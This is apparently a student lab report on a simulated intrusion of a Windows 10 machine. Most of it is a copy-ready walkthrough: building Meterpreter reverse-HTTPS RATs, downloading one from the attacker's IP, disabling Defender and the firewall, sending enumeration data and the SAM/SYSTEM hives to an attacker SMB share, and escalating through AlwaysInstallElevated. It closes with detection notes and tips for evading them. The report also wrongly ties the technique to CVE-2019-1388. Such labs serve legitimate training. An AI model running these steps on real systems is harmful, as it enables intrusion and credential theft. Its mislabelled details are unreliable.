## Executive Summary
This report documents a simulated adversarial campaign against a Windows 10 target across five phases, demonstrating a complete attack lifecycle from initial access through privilege escalation and log analysis. Initial access was achieved by simulating a darknet credential breach and deploying a Meterpreter HTTPS reverse shell. Host enumeration was performed using Meterpreter modules and a custom PowerShell script, with collected data exfiltrated to the C2 server over SMB. Privilege escalation from champuser to NT AUTHORITY\SYSTEM was achieved by exploiting the AlwaysInstallElevated policy misconfiguration, with SYSTEM access verified by creating a Volume Shadow Copy and dumping local account NTLM hashes using Impacket’s secretsdump. Sysmon log analysis revealed that initial payload delivery was the most detectable phase while SMB exfiltration represented the lowest detection risk across the campaign.

# Phase 0: Rat Development
* Create 2 RATs using msfvenom's reverse https:
```
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<KALI_IP> LPORT=12443 -f exe -o ~/Desktop/rat1.exe
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<KALI_IP> LPORT=13443 -f exe -o ~/Desktop/rat2.exe
```
<img width="662" height="440" alt="{FF6A34B7-F74E-4FDE-9362-D88C9E9BEEB3}" src="https://github.com/user-attachments/assets/ba518793-2c11-4c84-91f6-d8dfbce458d6" /><br>
* Should be kinda tiny 

Setup a listener:
```
msfconsole -q

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.39
set LPORT 12443
set ExitOnSession false
exploit -j
```

### Justification Table
**parameter** | **value** | **explanation**
|-|-|-|
payload | windows/x64/meterpreter/reverse_https | matches payload created
LHOST | 10.0.17.39 | matches LHOST set in rat executable 
LPORT| 12443 | matches LPORT set in rat executable 
ExitOnSession | false | Keeps listener active after establishing a connection
exploit -j | background job | keeps msfconsole usable while waiting for callback

# Phase 1: Initial Access and Payload Development Development
## Option B: Darknet Credential Simulation
### Authentication
Use stolen credentials in an RDP session to access the windows machine.
```
xfreerdp3 /u:champuser /p:<PASSWORD> /v:<WINDOWS_IP>:3389 /cert:ignore /dynamic-resolution
```
<img width="777" height="214" alt="{714EC7A2-67FE-4614-BA87-E6728C03315A}" src="https://github.com/user-attachments/assets/baccfff3-6f66-415a-b5cf-82d0feb4fc39" />

### Payload Deployment
Host a server on kali to begin transfer process.
```
python3 -m http.server 8000
```
In RDP, curl the RAT.
```
curl.exe http://10.0.17.39:8000/rat1.exe -o C:\Users\champuser\Desktop\rat1.exe
```
<img width="800" height="267" alt="{B851F9CB-70E6-4F12-8DA9-4EF2771AC119}" src="https://github.com/user-attachments/assets/84d562f5-35fa-4ba8-b17e-3672fc244e9e" />

### Execution
Disable defender and firewall.
```
powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"
powershell -Command "Set-NetFirewallProfile -All -Enabled False"
```
Execute the RAT
```
C:\Users\champuser\rat1.exe
```
<img width="985" height="282" alt="{DF010558-32DB-474E-8402-9C904341A414}" src="https://github.com/user-attachments/assets/8275b5ae-288e-4c57-8c47-a05b77a52561" />

### Verification 
Confirm session activated
```
sessions -l
sessions -i 1
getuid
```
<img width="705" height="276" alt="{5FF36EB7-B45F-43EE-A0F5-DD10D12ED1E9}" src="https://github.com/user-attachments/assets/cde81ed6-a987-472c-b013-2f1ee2ca0d11" />

## Report

### Describe the chosen access vector and the social engineering or credential acquisition premise.
The simulated scenario is a darknet credential breach. Champuser’s username and password were obtained from a previously leaked credential database (such as those sold on darknet markets following corporate data breaches). This is a realistic attack vector since credential stuffing attacks using leaked databases are one of the most common initial access methods used by threat actors today.

### Session Output Breakdown
| Field | Meaning |
|-|-|
ID | Unique session identifier taht's used to interact with or kill a specific session (`sessions -i 1`)
Name | Optional label assigned to a session
Type | Payload type and architecture (`meterpreter x64/windows` is a 64-bit Windows Meterpreter session)
Information | The hostname and username the session is running under
Connection | Shows C2 and target info: `LHOST:LPORT → target IP:ephemeral port`

### CLI commands used to verify the foothold was established as champuser.
`getuid` confirms the session is running as champuser, not SYSTEM or Administrator

# Phase 2: Host Enumeration and Data Staging
## Module Execution
### Sysinfo
* Run: `sysinfo`
* Information given: OS version, architecture, hostname, domain, logged-in user
* Screenshot 
<img width="434" height="133" alt="{6A21D628-D767-4628-AFB0-CA2476AFDB82}" src="https://github.com/user-attachments/assets/b3c51ca1-e3a8-4f10-826d-769a2f78a0f5" />
 

### Getprivs
* Run: `getprivs`
* Information given: Tells an attacker which privilege escalation techniques are available and whether token impersonation attacks are possible.
* Screenshot 
<img width="252" height="194" alt="{89A2F22F-0D59-421E-888C-0F1F0FD2D2E9}" src="https://github.com/user-attachments/assets/fa559d1d-5997-4a94-9458-809001c2171c" />


### Arp
* Run: `arp`
* Information given: ARP cache revealing other live hosts on the network for lateral movement
* Screenshot 
<img width="650" height="199" alt="{CA9CCBB0-A11D-4325-8D0E-13557C91491C}" src="https://github.com/user-attachments/assets/e243bfe9-5dfe-4d2f-8722-72c191c98a98" />


### Idletime
* Run: `idletime`
* Information given: How long the user has been idle. This gives more operational awareness
* Screenshot 
<img width="256" height="41" alt="{3F8C37B7-8B4A-4D43-8520-DA4E6594D044}" src="https://github.com/user-attachments/assets/32cb9c71-df99-45e8-a332-72ee0b2ee1e5" />


### Netstat
* Run: `netstat -an`
* Information given: Active connections, listening ports, and communicating hosts
* Screenshot 
<img width="710" height="209" alt="{81D0F12C-CEE0-44BF-8D59-1D2041CDEE50}" src="https://github.com/user-attachments/assets/6f32ad1f-25f4-4f33-bb8a-329691a5d981" />

## Custom Script Deployment
Copy this script into notepad then save it as `EnumerationScript.ps1`
```
whoami /all > C:\temp\enum_out\01_user_groups_privileges.txt 2>&1

tasklist > C:\temp\enum_out\02_running_processes.txt 2>&1

netstat -ano > C:\temp\enum_out\03_network_connections.txt 2>&1

sc.exe query > C:\temp\enum_out\04_running_services.txt 2>&1

net.exe user > C:\temp\enum_out\05_local_users.txt 2>&1

net.exe localgroup > C:\temp\enum_out\06_local_groups.txt 2>&1

net.exe localgroup Administrators > C:\temp\enum_out\07_administrators.txt 2>&1

ipconfig /all > C:\temp\enum_out\08_network_configuration.txt 2>&1

netsh advfirewall show allprofiles > C:\temp\enum_out\09_firewall_policies.txt 2>&1

arp -a > C:\temp\enum_out\10_arp_table.txt 2>&1

net.exe session > C:\temp\enum_out\11_smb_sessions.txt 2>&1

systeminfo > C:\temp\enum_out\12_system_information.txt 2>&1
```

On your meterpreter session run:
`
shell
powershell C:\temp\EnumerationScript
exit
`
> Will give you an "Access is denied" error but it still works so ignore it

Output in C:\temp:<br>
<img width="382" height="258" alt="{CDF4C677-456A-40CD-A0F4-C29E1B36AA3F}" src="https://github.com/user-attachments/assets/12b7e734-01d0-472f-83b5-a7e5e483984d" />
## Data Consolidation
### Compress using powershell's Compress-Archive
```
shell
powershell -Command "Compress-Archive -Path C:\temp\enum_out\* -DestinationPath C:\temp\staged.zip -Force"
exit
```
Result:<br>
<img width="890" height="139" alt="{4EBF37BE-89B0-46B4-A01B-265BE211FF99}" src="https://github.com/user-attachments/assets/1adaffd9-2ecc-420f-b967-6329706c32ee" />

# Phase 3: Non-Standard Exfiltration
## Method used: SMB file sharing
### Justification:
SMB port 445 is constantly active in Windows enterprise environments for file sharing, printer sharing, and domain authentication. A single file copy over SMB looks identical to a user copying a file to a network share, which is completely normal behavior in most organizations.
### Detection:
Internal SMB traffic between Windows machines is normal, but SMB connections leaving the network to an external IP (like a Kali C2) should never occur. Firewall rules blocking outbound port 445 to non-internal subnets would have prevented this entirely and alerted on the attempt.
## Transfer and decompression
### Set up a SMB share on kali
```
sudo apt install samba -y

# Create a shared file 
mkdir -p /home/champuser/Desktop/smb_exfil
sudo chmod 777 /home/champuser/Desktop/smb_exfil

# Configure samba
sudo nano /etc/samba/smb.conf
```

Add a samba user:
```
sudo smbpasswd -a champuser
```

Add this to the bottom of the file:
```
[exfil]
path = /home/champuser/Desktop/smb_exfil
browseable = yes
writable = yes
guest ok = yes
create mask = 0777
```
Example:<br>
<img width="342" height="117" alt="{2C4FF290-02DC-466C-AEB6-0BD799379E19}" src="https://github.com/user-attachments/assets/de09403a-9061-4ec8-aaec-fba751229cb3" />

Start samba
```
sudo systemctl start smbd nmbd
```

### In meterpreter
```
shell
net use \\<KALI_IP>\exfil <samba password> /user:champuser
copy C:\temp\staged.zip \\<KALI_IP>\exfil\staged.zip

# Disconnect when done
net use \\<KALI_IP>\exfil /delete
```
### Verification
```
ls -lh /home/champuser/Desktop/smb_exfil/
```
Output:<br>
<img width="491" height="71" alt="{B0A4F876-83B9-454D-B8DE-A4EFB99A5BB9}" src="https://github.com/user-attachments/assets/2120a30b-f819-4f2b-a78d-c6b27f3367af" />

### Decompression
```
unzip /home/champuser/Desktop/smb_exfil/staged.zip -d /home/champuser/Desktop/smb_exfil/extracted/
ls /home/champuser/Desktop/smb_exfil/extracted/
cat /home/champuser/Desktop/smb_exfil/extracted/
```
Output:<br>
<img width="569" height="340" alt="{8C0048B6-DA0F-469D-B7FD-CD20672AD0EC}" src="https://github.com/user-attachments/assets/84b87161-aa9e-49d5-ae6c-4710d7c87671" />

# Phase 4: Local Privilege Escalation
## Technical analysis of vulnerability
### Vulnerability: CVE-2019-1388 / Windows AlwaysInstallElevated
### Name: Windows Installer Elevation of Privilege — AlwaysInstallElevated Policy Misconfiguration
### Root Cause
`AlwaysInstallElevated` is a Windows Group Policy setting stored in two registry keys — `HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated` and `HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated`. When both keys are set to 1, Windows Installer is configured to run all `.msi` packages with SYSTEM privileges regardless of which user initiates the installation.

### Security Control Bypass
The exploit bypasses privilege restrictions entirely because it abuses a legitimate Windows feature rather than exploiting a bug. Windows Installer (`msiexec.exe`) is a trusted, signed Microsoft binary that legitimately runs with elevated privileges when this policy is set.

## Vulnerability Scanning
From your active Meterpreter session, use Metasploit’s local exploit suggester:
```
use post/multi/recon/local_exploit_suggester
set SESSION 1
run
```
Output should be a list of potential exploits:<br>
<img width="510" height="495" alt="{DD935E7F-F576-4F68-BA31-440C61CB674A}" src="https://github.com/user-attachments/assets/30b125af-c098-46a6-b00a-3a4e018206e1" />

## Exploitation
We will be using the established session from earlier in the lab, check the session id:
```
sessions -l
```

On meterpreter, start an exploit
```
use exploit/windows/local/always_install_elevated
set SESSION [session id]
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.39
set LPORT 15000
run
```

## Verification on Target
### VERY IMPORTANT!! The enter button does not work so use `Ctrl + J` for new line which works the same way with just a bit of delay!!!
Verify system access:
```
getuid
sysinfo
```
<img width="436" height="167" alt="{0A588631-D6EC-435D-82ED-C53981288200}" src="https://github.com/user-attachments/assets/34e96851-b7c3-4117-92b7-edd786f3c3bb" />

## Verification on C2
Verify access to system resources:
```
shell
wmic shadowcopy call create Volume="C:\"
vssadmin list shadows
```
<img width="706" height="459" alt="{CD5D3467-6FBA-4974-8FDC-2709555330F8}" src="https://github.com/user-attachments/assets/f7bd0f44-8fe3-454d-be1b-bb1b1ed08b5b" />

## Phase 2 link
`getprivs` from Phase 2 confirmed standard user privilege level with no administrative tokens making LPE necessary
`sysinfo` confirmed Windows 10 build 1809, a version where AlwaysInstallElevated misconfiguration is fully exploitable

## Exfiltrate Volume Shadow Copies
### Copy SAM and SYSTEM hives form shadow copy
```
copy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM" C:\temp\SAM_shadow
copy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM" C:\temp\SYSTEM_shadow
```
Output:<br>
<img width="750" height="197" alt="image" src="https://github.com/user-attachments/assets/18f3dbf5-407a-48ca-a42e-a0a98c8cc092" />

### Compress
```
powershell -Command "Compress-Archive -Path C:\temp\SAM_shadow,C:\temp\SYSTEM_shadow -DestinationPath C:\temp\shadow_exfil.zip -Force"
```
<img width="738" height="77" alt="image" src="https://github.com/user-attachments/assets/6cc67b75-ee6d-4132-8ec8-3eb8a1479ea3" />

Files in temp:<br>
<img width="217" height="182" alt="image" src="https://github.com/user-attachments/assets/1ded181c-ed4e-4808-a643-84ab88dfd34d" />

### Transfer via SMB:
On Kali:
```
sudo service smbd start
```
On windows:
```
net use \\<KALI_IP>\exfil <samba password> /user:champuser
copy C:\temp\shadow_exfil.zip \\10.0.17.39\exfil\shadow_exfil.zip
net use \\10.0.17.39\exfil /delete
```

### Extract
```
unzip /home/kali/Desktop/smb_exfil/shadow_exfil.zip -d /home/kali/Desktop/smb_exfil/shadow_extracted/
```
Extracted files:<br>
<img width="415" height="135" alt="image" src="https://github.com/user-attachments/assets/70d80f80-8426-4690-a0a1-18c25d55404e" />

# Phase 5: Log Analysis and Detection Evasion Review
## Log Collection
In your meterpreter shell, filter logs for Process Creation and save to a `.txt` file:
```
powershell -Command "wevtutil qe Microsoft-Windows-Sysmon/Operational '/q:*[System[EventID=1]]' /f:text /rd:true | Out-File C:\temp\sysmon_logs.txt"
```
> Through powershell because it handles redirection better

25MB file in C:\temp:<br>
<img width="707" height="380" alt="{E36085FE-7AAF-44B9-B175-5170AF72E456}" src="https://github.com/user-attachments/assets/9f4723f0-4832-487a-ae2c-c71931592e98" />

Transfer via smb
```
net use \\<KALI_IP>\exfil <samba password> /user:champuser
copy C:\temp\sysmon_logs.txt \\<KALI_IP>\exfil\sysmon_logs.txt
```
Successful transfer:<br>
<img width="680" height="146" alt="{250D525D-A806-406E-841C-90C7D046ECD9}" src="https://github.com/user-attachments/assets/b6eaa8c6-6696-4394-be9d-96df03504431" />

Check it landed correctly
```
ls -lh /home/champuser/Desktop/smb_exfil/sysmon_logs.txt
```
Output:<br>
<img width="538" height="69" alt="{FC9D6313-EAB1-4AF8-A4E6-A3B50F9B804F}" src="https://github.com/user-attachments/assets/c89ee4a0-427c-4329-aab4-802d6066a285" />

## Report
### Relevant entries
| Timestamp | Process name | Parent Process | Command Line | Phase |
| - | - | - | - | - |
| 2026-10-11T13:49 | curl.exe | cmd.exe | `curl.exe http://10.0.17.39:8000/rat1.exe -o C:\Users\champuser\Desktop\rat1.exe` | Phase 1 |
| 2026-10-11T13:53 | rat1.exe | explorer.exe | `C:\Users\champuser\Desktop\rat1.exe` | Phase 1 |
| 2026-10-11T16:04 | arp.exe | powershell.exe | `"C:\Windows\system32\ARP.EXE" -a` | Phase 2 |
| 2026-10-11T16:16 | powershell.exe | cmd.exe | `powershell -Command "Compress-Archive -Path C:\temp\enum_out\* -DestinationPath C:\temp\staged.zip -Force"` | Phase 2 | 
| 2026-10-11T17:10 | net.exe | cmd.exe | `net use \\10.0.17.39\exfil password /u:champuser` | Phase 3 |
| 2026-10-11T22:00 | WMIC.exe | cmd.exe | `wmic shadowcopy call create Volume="C:\"` | Phase 4 | 
| 2026-10-11T22:03 | vssadmin.exe | cmd.exe | `vssadmin list shadows` | Phase 4 | 

### High Likelihood
* **curl.exe** - The curl command line contains two major indicators that standard enterprise detection rules would flag immediately: an executable being downloaded from a raw IP address rather than a domain name, and the destination being a user-writable Desktop path rather than a legitimate software installation directory.
* **rat.exe** - The execution of rat1.exe presents multiple high-confidence detection indicators. The binary has no file version metadata, no digital signature, and no company or product information, all fields that legitimate software always populates.
* **net.exe** - The net use command mapping a share to an external IP address using explicit credentials on the command line is a strong indicator of lateral movement or exfiltration activity.

### Medium Likelihood
* **wmic.exe** - The `wmic shadowcopy call create` command is a known defense evasion and impact technique frequently used by ransomware and APT actors. The command pattern is well documented in threat intelligence.
* **powershell.exe** - The PowerShell `Compress-Archive` command is a legitimate Windows built-in cmdlet used regularly by administrators and users, making it significantly harder to detect than the Phase 1 events. However the specific pattern of compressing files from `C:\temp\enum_out\*` into a staged archive is consistent with data staging behavior prior to exfiltration.

### Low Likelihood
* **LOLBins** - Signed Microsoft tools that appears in normal Windows environments daily. Standard signature-based antivirus solutions will never flag these binaries as malicious since they are trusted system components. Detection requires behavioral analysis
* **vssadmin** - The `vssadmin list shadows` command is a read-only enumeration of existing shadow copies and is significantly less suspicious than creation or deletion commands. System administrators routinely run this command for backup verification purposes.

## Improvements
### Detection Logic
* Alert when known LOLBins are spawned by unusual parent processes (e.g. `msiexec.exe` spawned by anything other than `explorer.exe` or `services.exe`).

## TTPs
* Renaming rat1.exe to a legitimate-sounding Windows process name such as `RuntimeBroker.exe` or `SearchIndexer.exe`
* Hosting on a domain name rather than the raw Kali IP address.